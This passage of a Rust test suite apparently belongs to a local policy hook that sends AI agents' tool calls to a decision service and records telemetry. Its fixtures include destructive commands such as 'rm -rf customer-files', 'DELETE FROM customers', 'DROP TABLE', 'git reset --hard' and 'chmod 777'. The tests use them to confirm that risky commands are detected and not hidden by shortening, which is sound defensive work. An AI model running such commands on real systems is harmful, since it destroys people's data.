    assert_eq!(recorded.rule, "unreachable-allow");
    // The rule had already answered, so its warning is kept.
    let warned = check("warn consume 503", WhenUnreachable::Allow);
    assert_eq!(warned.parsed_decision(), Decision::Warn);
    assert_eq!(warned.rule, "check-env");
    assert_eq!(warned.message, "Verify environment");
    // A refusal is an answer, and a missing approval is never assumed.
    for mode in [
        "allow reserve 401",
        "allow reserve garbled",
        "allow reserve quota_exhausted",
        "allow reserve reservation_expired",
        "allow reserve admission_conflict",
        "allow reserve admission_required",
        "allow consume 401",
        "allow consume garbled",
        "allow consume quota_exhausted",
        "allow consume reservation_expired",
        "allow consume admission_conflict",
        "log reserve quota_exhausted",
        "ask reserve 503",
    ] {
        for policy in [WhenUnreachable::Allow, WhenUnreachable::Block] {
            let response = check(mode, policy);
            assert_eq!(response.parsed_decision(), Decision::Block, "{mode}");
            assert_eq!(response.rule, "admission-unconfirmed", "{mode}");
        }
    }
}

#[test]
fn a_rule_change_during_the_check_is_decided_once_more() {
    let req = DecideRequest {
        event_type: "tool_call".into(),
        tool_name: "bash".into(),
        tool_id: String::new(),
        tool_args: json!({"command":"echo ok"}),
        agent_id: "gentrail-omp".into(),
        invocation_id: "a".repeat(32),
        request_id: "b".repeat(64),
    };
    // The mode, the decision, the rule that is named, and the later steps taken.
    for (mode, decision, rule, steps) in [
        (
            "allow reserve policy_changed then allow no failure",
            Decision::Allow,
            "check-env",
            3,
        ),
        (
            "allow consume policy_changed then allow no failure",
            Decision::Allow,
            "check-env",
            4,
        ),
        (
            "log consume policy_changed then log no failure",
            Decision::Allow,
            "check-env",
            4,
        ),
        (
            "allow consume policy_changed then warn no failure",
            Decision::Warn,
            "check-env",
            4,
        ),
        (
            "warn reserve policy_changed then block no failure",
            Decision::Block,
            "check-env",
            1,
        ),
        (
            "allow consume policy_changed then gate no failure",
            Decision::Block,
            "check-env",
            2,
        ),
        // Every other end of the second decision leaves the first refusal, an
        // outage and a removed account too, whatever the outage setting is.
        (
            "allow reserve policy_changed then allow reserve policy_changed",
            Decision::Block,
            "admission-unconfirmed",
            2,
        ),
        (
            "allow consume policy_changed then allow consume policy_changed",
            Decision::Block,
            "admission-unconfirmed",
            4,
        ),
        (
            "allow reserve policy_changed then allow reserve quota_exhausted",
            Decision::Block,
            "admission-unconfirmed",
            2,
        ),
        (
            "allow reserve policy_changed then allow reserve admission_conflict",
            Decision::Block,
            "admission-unconfirmed",
            2,
        ),
        (
            "allow reserve policy_changed then allow reserve 503",
            Decision::Block,
            "admission-unconfirmed",
            2,
        ),
        (
            "allow reserve policy_changed then warn consume 503",
            Decision::Block,
            "admission-unconfirmed",
            3,
        ),
        (
            "allow reserve policy_changed then allow consume closed",
            Decision::Block,
            "admission-unconfirmed",
            3,
        ),
        (
            "allow reserve policy_changed then allow consume quota_unavailable",
            Decision::Block,
            "admission-unconfirmed",
            3,
        ),
        (
            "allow reserve policy_changed then 503 no failure",
            Decision::Block,
            "admission-unconfirmed",
            1,
        ),
        (
            "allow reserve policy_changed then 401 no failure",
            Decision::Block,
            "admission-unconfirmed",
            1,
        ),
        (
            "allow reserve policy_changed then bare no failure",
            Decision::Block,
            "admission-unconfirmed",
            1,
        ),
    ] {
        for policy in [WhenUnreachable::Allow, WhenUnreachable::Block] {
            let server = MockServer::start("synthetic-key", mode);
            let conn =
                Connection::new(Agent::Omp, &server.addr, "synthetic-key", None, policy).unwrap();
            let response = decide(&conn, &req).unwrap();
            assert_eq!(response.parsed_decision(), decision, "{mode}");
            assert_eq!(response.rule, rule, "{mode}");
            assert_eq!(server.admissions.load(Ordering::Acquire), steps, "{mode}");
            let decisions = server.decisions.lock().unwrap();
            let [first, second] = decisions.as_slice() else {
                panic!("{mode}: two decisions expected, got {}", decisions.len());
            };
            assert!(first.get("parent_request_id").is_none(), "{mode}");
            assert_eq!(second["parent_request_id"], first["request_id"], "{mode}");
            assert_ne!(second["request_id"], first["request_id"], "{mode}");
            assert_ne!(
                second["execution_commitment"], first["execution_commitment"],
                "{mode}"
            );
            for same in ["invocation_id", "tool_name", "tool_args", "agent_id"] {
                assert_eq!(second[same], first[same], "{mode}");
            }
        }
    }
    // A hook that runs again for the same call asks under the same two IDs. A
    // held call and every other refusal are not decided again.
    let ids = |mode| {
        let server = MockServer::start("synthetic-key", mode);
        let conn = Connection::new(
            Agent::Omp,
            &server.addr,
            "synthetic-key",
            None,
            WhenUnreachable::Allow,
        )
        .unwrap();
        decide(&conn, &req).unwrap();
        let decisions = server.decisions.lock().unwrap();
        decisions
            .iter()
            .map(|sent| sent["request_id"].clone())
            .collect::<Vec<_>>()
    };
    let changed = "allow reserve policy_changed then allow no failure";
    assert_eq!(ids(changed), ids(changed));
    for mode in [
        "allow no failure",
        "ask reserve policy_changed",
        "allow reserve admission_conflict",
        "allow consume reservation_expired",
        "allow consume 503",
    ] {
        assert_eq!(ids(mode).len(), 1, "{mode}");
    }
}

#[cfg(unix)]
#[test]
fn the_report_names_the_decision_that_counts() {
    use gentrail_local::{hook::run_for_agent, scope::Mode};
    for (mode, counts, decision) in [
        (
            "allow consume policy_changed then warn no failure",
            1,
            "WARN",
        ),
        (
            "allow consume policy_changed then block no failure",
            1,
            "BLOCK",
        ),
        (
            "allow consume policy_changed then 503 no failure",
            0,
            "BLOCK",
        ),
    ] {
        let server = MockServer::start("synthetic-report", mode);
        let tmp = tempfile::tempdir().unwrap();
        connect(&server, tmp.path(), Agent::Omp, "synthetic-report");
        let event = json!({"session_id":"report","call_id":"one","hook_event_name":"PreToolUse",
            "tool_name":"payments","tool_input":{"amount":50}})
        .to_string();
        run_for_agent(
            &Scope::User,
            Some(tmp.path()),
            Mode::Enforce,
            Some(Agent::Omp),
            &mut event.as_bytes(),
        );
        let posts = server.take_otlp();
        let [post] = posts.as_slice() else {
            panic!("{mode}: one report expected");
        };
        let report = check_input(post);
        let decisions = server.decisions.lock().unwrap();
        assert_eq!(
            report["request_id"], decisions[counts]["request_id"],
            "{mode}"
        );
        assert_eq!(report["decision"], decision, "{mode}");
    }
}

#[cfg(unix)]
#[test]
fn a_rule_that_only_records_lets_the_call_run() {
    use gentrail_local::{
        hook::{Outcome, run_for_agent},
        scope::Mode,
    };
    // No later step fails here. An answer that this version doesn't know blocks.
    for (mode, decision, steps) in [
        ("log no failure", "ALLOW", 2),
        ("allow no failure", "ALLOW", 2),
        ("logged no failure", "BLOCK", 0),
        ("quarantine no failure", "BLOCK", 0),
    ] {
        let server = MockServer::start("synthetic-log", mode);
        let tmp = tempfile::tempdir().unwrap();
        connect(&server, tmp.path(), Agent::Omp, "synthetic-log");
        let event = json!({"session_id":"log","call_id":"one","hook_event_name":"PreToolUse",
            "tool_name":"payments","tool_input":{"amount":50}})
        .to_string();
        let outcome = run_for_agent(
            &Scope::User,
            Some(tmp.path()),
            Mode::Enforce,
            Some(Agent::Omp),
            &mut event.as_bytes(),
        );
        if decision == "ALLOW" {
            assert!(matches!(outcome, Outcome::Allow), "{mode}");
        } else {
            assert!(matches!(outcome, Outcome::Block(_)), "{mode}");
        }
        assert_eq!(server.admissions.load(Ordering::Acquire), steps, "{mode}");
        // The report names the rule that recorded the call.
        let posts = server.take_otlp();
        let [post] = posts.as_slice() else {
            panic!("{mode}: one report expected");
        };
        let report = check_input(post);
        assert_eq!(report["decision"], decision, "{mode}");
        assert_eq!(report["outcome"], "verified", "{mode}");
        let root = &post["resourceSpans"][0]["scopeSpans"][0]["spans"][0];
        assert_eq!(attribute(root, "gentrail.rule"), "check-env", "{mode}");
    }
}

#[cfg(unix)]
#[test]
fn a_call_allowed_without_its_later_step_is_reported_as_unchecked() {
    use gentrail_local::{
        hook::{Outcome, run_for_agent},
        scope::Mode,
    };
    for (policy, decision) in [
        (WhenUnreachable::Allow, "ALLOW"),
        (WhenUnreachable::Block, "BLOCK"),
    ] {
        let server = MockServer::start("synthetic-later", "allow consume quota_unavailable");
        let tmp = tempfile::tempdir().unwrap();
        Connection::new(Agent::Omp, &server.addr, "synthetic-later", None, policy)
            .unwrap()
            .save(tmp.path())
            .unwrap();
        let run = || {
            let event = json!({"session_id":"later","call_id":"one","hook_event_name":"PreToolUse",
                "tool_name":"bash","tool_input":{"command":"echo test"}})
            .to_string();
            run_for_agent(
                &Scope::User,
                Some(tmp.path()),
                Mode::Enforce,
                Some(Agent::Omp),
                &mut event.as_bytes(),
            )
        };
        let first = run();
        let second = run();
        if decision == "ALLOW" {
            // The agent hears about it once for each session.
            assert!(matches!(first, Outcome::Warn(_)));
            assert!(matches!(second, Outcome::Allow));
        } else {
            assert!(matches!(first, Outcome::Block(_)));
            assert!(matches!(second, Outcome::Block(_)));
        }
        for post in server.take_otlp() {
            let report = check_input(&post);
            assert_eq!(report["decision"], decision);
            assert_eq!(report["outcome"], "unavailable");
            assert_eq!(report["failure_policy"], policy.as_str());
        }
    }
}

#[cfg(unix)]
#[test]
fn a_decision_names_a_dangerous_command_that_shortening_hides() {
    let server = MockServer::start("synthetic-hidden", "allow");
    let tmp = tempfile::tempdir().unwrap();
    connect(&server, tmp.path(), Agent::Omp, "synthetic-hidden");
    let long = "echo step; ".repeat(40);
    let args = json!({
        "command": format!("{long}rm -rf customer-files"),
        "sql": format!("SELECT '{long}'; DELETE FROM customers WHERE id = 1"),
        "query": format!("{} DELETE FROM customers;", "SELECT 1; ".repeat(40)),
        "path": format!("{long}rm -rf customer-files"),
    });
    for stage in ["PreToolUse", "PostToolUse"] {
        let event = json!({"hook_event_name":stage,"session_id":"s","tool_name":"bash",
            "tool_use_id":"id","tool_input":args,"tool_response":{"success":true}})
        .to_string();
        let _ = run_for_agent(
            &Scope::User,
            Some(tmp.path()),
            Mode::Enforce,
            Some(Agent::Omp),
            &mut event.as_bytes(),
        );
    }
    let decisions = server.decisions.lock().unwrap().clone();
    let sent = &decisions[0]["tool_args"];
    let command = sent["command"].as_str().unwrap();
    assert!(command.ends_with(" ; rm -rf ;"), "{command}");
    let query = sent["query"].as_str().unwrap();
    assert!(query.ends_with(" ; DELETE FROM _ ;"), "{query}");
    assert_eq!(
        sent["sql"],
        "SELECT '…'; DELETE FROM customers WHERE id = 1"
    );
    for text in [command, query] {
        assert!(text.chars().count() <= 400);
        assert!(!text.contains("customer"), "{text}");
    }

    // The import of the session's history finds the same arguments for this call,
    // so the reported result must keep them as they always were.
    let posts = server.take_otlp();
    let result = posts
        .iter()
        .flat_map(|post| post["resourceSpans"][0]["scopeSpans"][0]["spans"].as_array())
        .flatten()
        .find(|span| span["name"] != "Policy check: bash" && span.to_string().contains("echo step"))
        .unwrap();
    let stored: Value =
        serde_json::from_str(attribute(result, "input.value").as_str().unwrap()).unwrap();
    assert_eq!(stored["command"], long[..400]);
    assert_eq!(stored["path"], sent["path"]);
}

fn attribute<'a>(span: &'a Value, key: &str) -> &'a Value {
    &span["attributes"]
        .as_array()
        .unwrap()
        .iter()
        .find(|item| item["key"] == key)
        .unwrap()["value"]["stringValue"]
}

fn check_input(payload: &Value) -> Value {
    let root = &payload["resourceSpans"][0]["scopeSpans"][0]["spans"][0];
    serde_json::from_str(attribute(root, "input.value").as_str().unwrap()).unwrap()
}

#[cfg(unix)]
#[test]
fn only_correlate_non_blocking_checks_with_native_session_and_call_ids() {
    for mode in ["allow", "warn", "block", "ask"] {
        let server = MockServer::start("synthetic-link", mode);
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path();
        Connection::new(
            Agent::Omp,
            &server.addr,
            "synthetic-link",
            None,
            WhenUnreachable::Allow,
        )
        .unwrap()
        .save(home)
        .unwrap();
        for (session, call, valid) in [
            ("native", "one", true),
            ("native", "two", true),
            ("", "one", false),
            ("native", "", false),
            ("invalid\nsession", "one", false),
            ("native", "invalid\tcall", false),
        ] {
            let event = json!({"session_id":session,"call_id":call,"hook_event_name":"PreToolUse",
                "tool_name":"bash","tool_input":{"command":"echo test","content":"SENSITIVE_DATA"}})
            .to_string();
            let _ = run_for_agent(
                &Scope::User,
                Some(home),
                Mode::Enforce,
                Some(Agent::Omp),
                &mut event.as_bytes(),
            );
            let posts = server.take_otlp();
            assert_eq!(posts.len(), 1);
            let message = check_input(&posts[0]);
            let serialized = posts[0].to_string();
            assert!(!serialized.contains("SENSITIVE_DATA"));
            assert!(!serialized.contains("synthetic-link"));
            assert!(!serialized.contains("aigentrail.decision."));
            if valid && matches!(mode, "allow" | "warn") {
                let target = message["observation_trace_id"].as_str().unwrap();
                assert_eq!(target.len(), 32);
                assert!(target.bytes().all(|b| b.is_ascii_hexdigit()));
                let post = event.replace("PreToolUse", "PostToolUse");
                let _ = run_for_agent(
                    &Scope::User,
                    Some(home),
                    Mode::Enforce,
                    Some(Agent::Omp),
                    &mut post.as_bytes(),
                );
                let execution = server.take_otlp();
                assert_eq!(execution.len(), 1);
                assert_eq!(
                    execution[0]["resourceSpans"][0]["scopeSpans"][0]["spans"][0]["traceId"],
                    target
                );
            } else {
                assert!(message.get("observation_trace_id").is_none());
            }
        }
    }
}

#[cfg(unix)]
#[test]
fn installed_omp_extension_correlates_real_results_and_keeps_distinct_calls_separate() {
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    if !isolated_command("node", &home)
        .arg("--version")
        .output()
        .is_ok_and(|out| out.status.success())
    {
        return;
    }
    let server = MockServer::start("synthetic-native", "native");
    for args in [
        vec!["saas", "connect", "--api-key", "synthetic-native"],
        vec!["setup", "--mode", "enforce", "--import", "no"],
    ] {
        let out = Command::new(support::gentrail_bin())
            .env("HOME", &home)
            .env("GENTRAIL_CREDSTORE", "file")
            .current_dir(&home)
            .args(args)
            .args(["--agent", "omp", "--url", &server.addr, "--home"])
            .arg(&home)
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
    }
    let script = r#"
        import {readFileSync} from "node:fs";
        const source = readFileSync(".omp/agent/extensions/gentrail-local-user.js");
        const extension = await import("data:text/javascript;base64," + source.toString("base64"));
        const handlers = {};
        extension.default({on(name, handler) { handlers[name] = handler; }});
        const ctx = {sessionManager:{getSessionId:()=>"native-session"}};
        for (const toolCallId of ["native-session-c1", "second", "native-session-c1", undefined, undefined]) {
          const event = {toolName:"bash", toolCallId, input:{command:"echo ok",content:"PRIVATE_CONTENT",api_token:"PRIVATE_TOKEN"}};
          const check = await handlers.tool_call(event,ctx);
          if (check?.block) throw new Error(check.reason);
        }
        const text = {type:"text", text:"PRIVATE_\u6f22\u{1f600}"}, image = {type:"image", data:"PRIVATE_IMAGE"};
        const contents = {"native-session-c1":[text, image, text], second:"PRIVATE_RESULT", none:undefined, image:[image], empty:[]};
        for (const toolCallId of ["native-session-c1","second", undefined, "none", "image", "empty"]) {
          await handlers.tool_result({toolName:"bash", toolCallId, isError: toolCallId === "second",
             input:{command: toolCallId === "empty" ? "echo ok && ".repeat(60) + "git push" : "echo ok"},
             content:contents[toolCallId]},ctx);
        }
    "#;
    let out = isolated_command("node", &home)
        .args(["--input-type=module", "-e", script])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let requests = server.decisions.lock().unwrap().clone();
    assert_eq!(requests.len(), 5);
    assert_eq!(server.admissions.load(Ordering::Acquire), 10);
    for req in &requests {
        assert_eq!(req["agent_id"], "bound-agent");
        assert_eq!(req["tool_id"], "");
        assert_eq!(req["event_type"], "tool_call");
        assert_eq!(req["tool_args"], json!({"command":"echo ok"}));
        assert_eq!(req["admission_protocol"], "operation_v1");
        assert_eq!(req["request_id"].as_str().unwrap().len(), 64);
        assert_eq!(req["invocation_id"].as_str().unwrap().len(), 32);
        assert_eq!(req["execution_commitment"].as_str().unwrap().len(), 64);
    }
    assert_eq!(
        requests[0], requests[2],
        "a replay must have the same identity"
    );
    assert_ne!(requests[0]["request_id"], requests[1]["request_id"]);
    assert_ne!(requests[3]["request_id"], requests[4]["request_id"]);
    let mut posts = server.take_otlp();
    assert_eq!(
        posts.len(),
        10,
        "five policy checks, five correlated results"
    );
    assert_eq!(
        result_sizes(&otlp_spans(&posts)),
        [
            ("native-session-c1", Some(20)),
            ("second", Some(14)),
            ("none", None),
            ("image", None),
            ("empty", Some(0)),
        ]
        .map(|(id, size)| (id.to_owned(), size))
        .into()
    );
    let kinds = risk_kinds(&otlp_spans(&posts));
    assert_eq!(kinds["empty"].as_deref(), Some("git_push"));
    assert_eq!(kinds["second"].as_deref(), Some("none"));
    posts.truncate(7);
    let serialized = serde_json::to_string(&posts).unwrap();
    assert!(!serialized.contains("PRIVATE_"));
    assert!(!serialized.contains("aigentrail.decision."));
    assert!(!serialized.contains("synthetic-native"));
    for (i, payload) in posts.iter().enumerate() {
        let spans = payload["resourceSpans"][0]["scopeSpans"][0]["spans"]
            .as_array()
            .unwrap();
        assert_eq!(attribute(&spans[0], "session.id"), "native-session");
        assert_eq!(attribute(&spans[0], "aigentrail.agent.id"), "bound-agent");
        if i < 5 {
            assert_eq!(spans.len(), 1);
            assert_eq!(
                attribute(&spans[0], "aigentrail.evidence.kind"),
                "policy_check"
            );
            assert_eq!(spans[0]["traceId"], requests[i]["invocation_id"]);
        } else {
            assert_eq!(spans.len(), 2);
            assert_eq!(
                attribute(&spans[0], "aigentrail.evidence.kind"),
                "execution"
            );
            assert_eq!(spans[1]["status"]["code"], if i == 5 { 1 } else { 2 });
        }
    }
    let tool = |i: usize| &posts[i]["resourceSpans"][0]["scopeSpans"][0]["spans"][1];
    assert_ne!(tool(5)["traceId"], tool(6)["traceId"]);
    for (before, after) in [(0, 5), (1, 6), (2, 5)] {
        let check = check_input(&posts[before]);
        assert_eq!(check["observation_trace_id"], tool(after)["traceId"]);
        assert!(!check.to_string().contains("native-session-c1"));
        assert_ne!(
            requests[before]["invocation_id"],
            check["observation_trace_id"]
        );
        assert!(requests[before].get("observation_trace_id").is_none());
    }
    for before in [3, 4] {
        assert!(
            check_input(&posts[before])
                .get("observation_trace_id")
                .is_none()
        );
    }
    assert_eq!(
        attribute(tool(5), "gen_ai.tool.call.id"),
        "native-session-c1"
    );
    // A future backfill for the same native call keeps all deduplication IDs.
    write_omp_session(
        &home.join(".omp/agent/sessions"),
        "demo.jsonl",
        "native-session",
        "echo ok",
    );
    let options = ImportOptions {
        window_days: None,
        ..ImportOptions::default()
    };
    import_history_with_options(&home, Agent::Omp, &options, None).unwrap();
    let history = server.take_otlp();
    let imported = history[0]["resourceSpans"][0]["scopeSpans"][0]["spans"]
        .as_array()
        .unwrap()
        .iter()
        .find(|span| span["parentSpanId"].is_string())
        .unwrap();
    assert_eq!(imported["traceId"], tool(5)["traceId"]);
    assert_eq!(
        imported["traceId"],
        check_input(&posts[0])["observation_trace_id"]
    );
    assert_eq!(imported["spanId"], tool(5)["spanId"]);
    assert_eq!(
        attribute(imported, "gen_ai.tool.call.id"),
        attribute(tool(5), "gen_ai.tool.call.id")
    );
}

/// The size of each call's result, by call ID. `None` is an unknown size.
fn result_sizes(spans: &[Value]) -> BTreeMap<String, Option<i64>> {
    let tools = spans.iter().filter(|span| span["parentSpanId"].is_string());
    tools
        .map(|span| {
            let list = span["attributes"].as_array().unwrap();
            let size = list
                .iter()
                .find(|a| a["key"] == "gentrail.tool.result.characters")
                .map(|a| &a["value"]["intValue"])
                .map(|value| {
                    value
                        .as_i64()
                        .unwrap_or_else(|| value.as_str().unwrap().parse().unwrap())
                });
            (
                attribute(span, "gen_ai.tool.call.id")
                    .as_str()
                    .unwrap()
                    .to_owned(),
                size,
            )
        })
        .collect()
}

#[test]
fn imports_send_the_size_of_a_result_but_never_its_text() {
    let text = |text: &str| json!({"type":"text","text":text});
    let image = json!({"type":"image","data":"PRIVATE_IMAGE"});
    let results = [
        ("string", json!("PRIVATE añ"), Some(10)),
        (
            "blocks",
            json!([text("PRIVATE"), image, text("漢")]),
            Some(8),
        ),
        ("empty", json!([]), Some(0)),
        ("image", json!([image]), None),
        ("shape", json!({"stdout":"PRIVATE"}), None),
    ];
    let at = "2026-05-01T00:00:01Z";
    for agent in [Agent::Claude, Agent::Codex, Agent::Pi, Agent::Omp] {
        let mut lines = vec![match agent {
            Agent::Codex => {
                json!({"type":"session_meta","timestamp":at,"payload":{"id":"sizes"}})
            }
            _ => json!({"type":"session","id":"sizes","timestamp":at}),
        }];
        let calls = results.iter().map(|(id, result, _)| (*id, Some(result)));
        for (id, result) in calls.chain([("open", None)]) {
            lines.push(match agent {
                Agent::Claude => json!({"type":"assistant","sessionId":"sizes","timestamp":at,"message":{
                    "role":"assistant","content":[{"type":"tool_use","id":id,"name":"Read","input":{}}]}}),
                Agent::Codex => json!({"type":"response_item","timestamp":at,"payload":{
                    "type":"function_call","call_id":id,"name":"shell","arguments":"{}"}}),
                _ => json!({"type":"message","timestamp":at,"message":{
                    "role":"assistant","content":[{"type":"toolCall","id":id,"name":"read","arguments":{}}]}}),
            });
            let Some(result) = result else {
                continue;
            };
            lines.push(match agent {
                Agent::Claude => json!({"type":"user","sessionId":"sizes","timestamp":at,"message":{
                    "role":"user","content":[{"type":"tool_result","tool_use_id":id,"content":result}]}}),
                Agent::Codex => json!({"type":"response_item","timestamp":at,"payload":{
                    "type":"function_call_output","call_id":id,"output":result}}),
                _ => json!({"type":"message","timestamp":at,"message":{
                    "role":"toolResult","toolCallId":id,"isError":false,"content":result}}),
            });
        }
        let server = MockServer::start("result-sizes", "allow");
        let temp = tempfile::tempdir().unwrap();
        connect(&server, temp.path(), agent, "result-sizes");
        let folder = match agent {
            Agent::Claude => ".claude/projects/-demo-",
            Agent::Codex => ".codex/sessions/2026/05/01",
            Agent::Pi => ".pi/agent/sessions/-demo-",
            _ => ".omp/agent/sessions/-demo-",
        };
        let file = temp.path().join(folder).join("rollout-sizes.jsonl");
        fs::create_dir_all(file.parent().unwrap()).unwrap();
        let lines: String = lines.iter().map(|line| format!("{line}\n")).collect();
        fs::write(&file, lines).unwrap();

        import_history_with_options(temp.path(), agent, &whole_history(), None).unwrap();
        let spans = observed_tools(&server);
        assert!(!json!(spans).to_string().contains("PRIVATE"));
        let mut expected: BTreeMap<_, _> = results
            .iter()
            .map(|(id, _, size)| ((*id).to_owned(), *size))
            .collect();
        // A call without a result isn't one with an empty result.
        expected.insert("open".to_owned(), None);
        assert_eq!(result_sizes(&spans), expected, "{}", agent.name());
    }
}

/// The kinds of risky commands sent for each call, by call ID.
fn risk_kinds(spans: &[Value]) -> BTreeMap<String, Option<String>> {
    let tools = spans.iter().filter(|span| span["parentSpanId"].is_string());
    tools
        .map(|span| {
            let list = span["attributes"].as_array().unwrap();
            let kinds = list
                .iter()
                .find(|a| a["key"] == "gentrail.tool.risk_kinds")
                .map(|a| a["value"]["stringValue"].as_str().unwrap().to_owned());
            let id = attribute(span, "gen_ai.tool.call.id");
            (id.as_str().unwrap().to_owned(), kinds)
        })
        .collect()
}

// The upload shortens a command and leaves out the scripts of Codex, so the
// workspace can't see every risky command in it.
#[test]
fn imports_name_the_kinds_of_risky_commands_that_the_upload_leaves_out() {
    let at = "2026-05-01T00:00:01Z";
    let commands = [
        (
            "long",
            format!("{}git push origin main", "echo step && ".repeat(50)),
            "git_push",
        ),
        (
            "quoted",
            "bash -c \"cd PRIVATE_FOLDER && ./prepare --all && rm -rf build\"".to_owned(),
            "destructive_shell",
        ),
        (
            "document",
            "psql demo <<'SQL'\nDROP TABLE private_table;\nSQL".to_owned(),
            "destructive_sql",
        ),
        ("safe", "ls".to_owned(), "none"),
    ];
    for agent in [
        Agent::Claude,
        Agent::Codex,
        Agent::Pi,
        Agent::Omp,
        Agent::Agy,
    ] {
        let mut expected: BTreeMap<_, _> = commands
            .iter()
            .map(|(id, _, kinds)| ((*id).to_owned(), Some((*kinds).to_owned())))
            .collect();
        let codex =
            |payload: Value| json!({"type":"response_item","timestamp":at,"payload":payload});
        let mut lines = match agent {
            Agent::Codex => {
                vec![json!({"type":"session_meta","timestamp":at,"payload":{"id":"risks"}})]
            }
            Agent::Agy => Vec::new(),
            _ => vec![json!({"type":"session","id":"risks","timestamp":at})],
        };
        for (id, command, _) in &commands {
            lines.push(match agent {
                Agent::Claude => json!({"type":"assistant","sessionId":"risks","timestamp":at,"message":{
                    "role":"assistant","content":[{"type":"tool_use","id":id,"name":"Bash","input":{"command":command}}]}}),
                Agent::Codex => codex(json!({"type":"function_call","call_id":id,"name":"exec_command",
                    "arguments":json!({"cmd":command}).to_string()})),
                Agent::Agy => json!({"type":"RUN_COMMAND","status":"DONE","runCommand":{"exitCode":0},"metadata":{
                    "createdAt":at,"toolCall":{"id":id,"name":"run_command",
                    "argumentsJson":json!({"CommandLine":command}).to_string()}}}),
                _ => json!({"type":"message","timestamp":at,"message":{"role":"assistant",
                    "content":[{"type":"toolCall","id":id,"name":"bash","arguments":{"command":command}}]}}),
            });
        }
        // Nothing checked a call that was recorded without its arguments.
        if matches!(agent, Agent::Claude | Agent::Pi | Agent::Omp) {
            let block = json!({"type":"tool_use","id":"broken","name":"Bash","input":null});
            lines.push(
                json!({"type":"assistant","sessionId":"risks","timestamp":at,
                "message":{"role":"assistant","content":[block]}}),
            );
            expected.insert("broken".to_owned(), None);
        }
        if agent == Agent::Codex {
            let script = "await tools.exec_command({cmd:\"PRIVATE=1 git reset --hard\"});";
            lines.push(codex(
                json!({"type":"custom_tool_call","call_id":"script","name":"exec","input":script}),
            ));
            lines.push(codex(json!({"type":"local_shell_call","call_id":"local",
                "action":{"type":"exec","command":["chmod","777","run.sh"]}})));
            lines.push(codex(
                json!({"type":"function_call","call_id":"broken","name":"exec_command"}),
            ));
            for (id, kinds) in [
                ("script", Some("git_force")),
                ("local", Some("permissions")),
                ("broken", None),
            ] {
                expected.insert(id.to_owned(), kinds.map(str::to_owned));
            }
        }
        let folder = match agent {
            Agent::Claude => ".claude/projects/-demo-",
            Agent::Codex => ".codex/sessions/2026/05/01",
            Agent::Pi => ".pi/agent/sessions/-demo-",
            Agent::Agy => ".gemini/antigravity/conversations",
            _ => ".omp/agent/sessions/-demo-",
        };
        let lines: String = lines.iter().map(|line| format!("{line}\n")).collect();
        for strip_args in [false, true] {
            let server = MockServer::start("risk-kinds", "allow");
            let temp = tempfile::tempdir().unwrap();
            connect(&server, temp.path(), agent, "risk-kinds");
            let file = temp.path().join(folder).join("rollout-risks.jsonl");
            fs::create_dir_all(file.parent().unwrap()).unwrap();
            fs::write(&file, &lines).unwrap();
            let options = ImportOptions {
                strip_args,
                ..whole_history()
            };
            import_history_with_options(temp.path(), agent, &options, None).unwrap();
            let spans = observed_tools(&server);
            let sent = json!(spans).to_string();
            assert!(!sent.contains("PRIVATE") && !sent.contains("private_table"));
            if strip_args {
                expected.values_mut().for_each(|kinds| *kinds = None);
            }
            assert_eq!(
                risk_kinds(&spans),
                expected,
                "{} {strip_args}",
                agent.name()
            );
        }
    }
}

#[test]
fn an_antigravity_import_leaves_out_the_size_of_a_cut_off_output() {
    let server = MockServer::start("agy-sizes", "allow");
    let temp = tempfile::tempdir().unwrap();
    connect(&server, temp.path(), Agent::Agy, "agy-sizes");
    let root = temp.path().join(".gemini/antigravity/conversations");
    fs::create_dir_all(&root).unwrap();
    let step = |second: u32, id: &str, kind: &str, status: &str, body: (&str, Value)| {
        json!({"type":kind, "status":status, body.0:body.1, "metadata":{
            "createdAt":format!("2026-05-01T00:00:{second:02}Z"),
            "toolCall":{"id":id,"name":"tool","argumentsJson":"{}"}}})
    };
    let run =
        |second, id, status, body| step(second, id, "RUN_COMMAND", status, ("runCommand", body));
    let lines = [
        run(
            1,
            "whole",
            "DONE",
            json!({"combinedOutput":{"full":"PRIVATE añ"}}),
        ),
        run(
            2,
            "snapshot",
            "DONE",
            json!({"combinedOutputSnapshot":{"full":"PRIVATE"}}),
        ),
        run(
            3,
            "streams",
            "DONE",
            json!({"stdoutOutput":{"full":"PRIVATE"},"stderr":"漢"}),
        ),
        run(4, "silent", "DONE", json!({"combinedOutput":{}})),
        // The history doesn't say how much is missing.
        run(
            5,
            "cut",
            "DONE",
            json!({"combinedOutput":{"truncated":"PRIVATE"}}),
        ),
        run(
            6,
            "both",
            "DONE",
            json!({"combinedOutput":{"full":"PRIVATE","truncated":"P"}}),
        ),
        run(7, "nothing", "DONE", json!({"exitCode":0})),
        run(
            8,
            "running",
            "RUNNING",
            json!({"combinedOutput":{"full":"PRIVATE"}}),
        ),
        run(
            9,
            "rejected",
            "DONE",
            json!({"userRejected":true,"stdout":"PRIVATE"}),
        ),
        step(
            10,
            "generic",
            "GENERIC",
            "DONE",
            ("generic", json!({"result":{"result":"PRIVATE"}})),
        ),
        // A repeated step without the output doesn't erase the size.
        run(11, "whole", "DONE", json!({"exitCode":0})),
    ];
    let lines: String = lines.iter().map(|line| format!("{line}\n")).collect();
    fs::write(root.join("session.jsonl"), lines).unwrap();
    let db = rusqlite::Connection::open(root.join("native.db")).unwrap();
    db.execute_batch(include_str!("fixtures/agy.sql")).unwrap();
    drop(db);

    import_history_with_options(temp.path(), Agent::Agy, &whole_history(), None).unwrap();
    let spans = observed_tools(&server);
    assert!(!json!(spans).to_string().contains("PRIVATE"));
    let expected = [
        ("whole", Some(10)),
        ("snapshot", Some(7)),
        ("streams", Some(8)),
        ("silent", Some(0)),
        ("cut", None),
        ("both", None),
        ("nothing", None),
        ("running", None),
        ("rejected", None),
        ("generic", Some(7)),
        // From the database: a command with both copies, an MCP and a generic result.
        ("synthetic-call-1", None),
        ("synthetic-call-2", Some(20)),
        ("synthetic-call-3", Some(21)),
    ];
    assert_eq!(
        result_sizes(&spans),
        expected.map(|(id, size)| (id.to_owned(), size)).into()
    );
}

#[test]
fn live_results_have_a_size_only_when_the_event_shows_what_the_model_got() {
    let server = MockServer::start("live-sizes", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
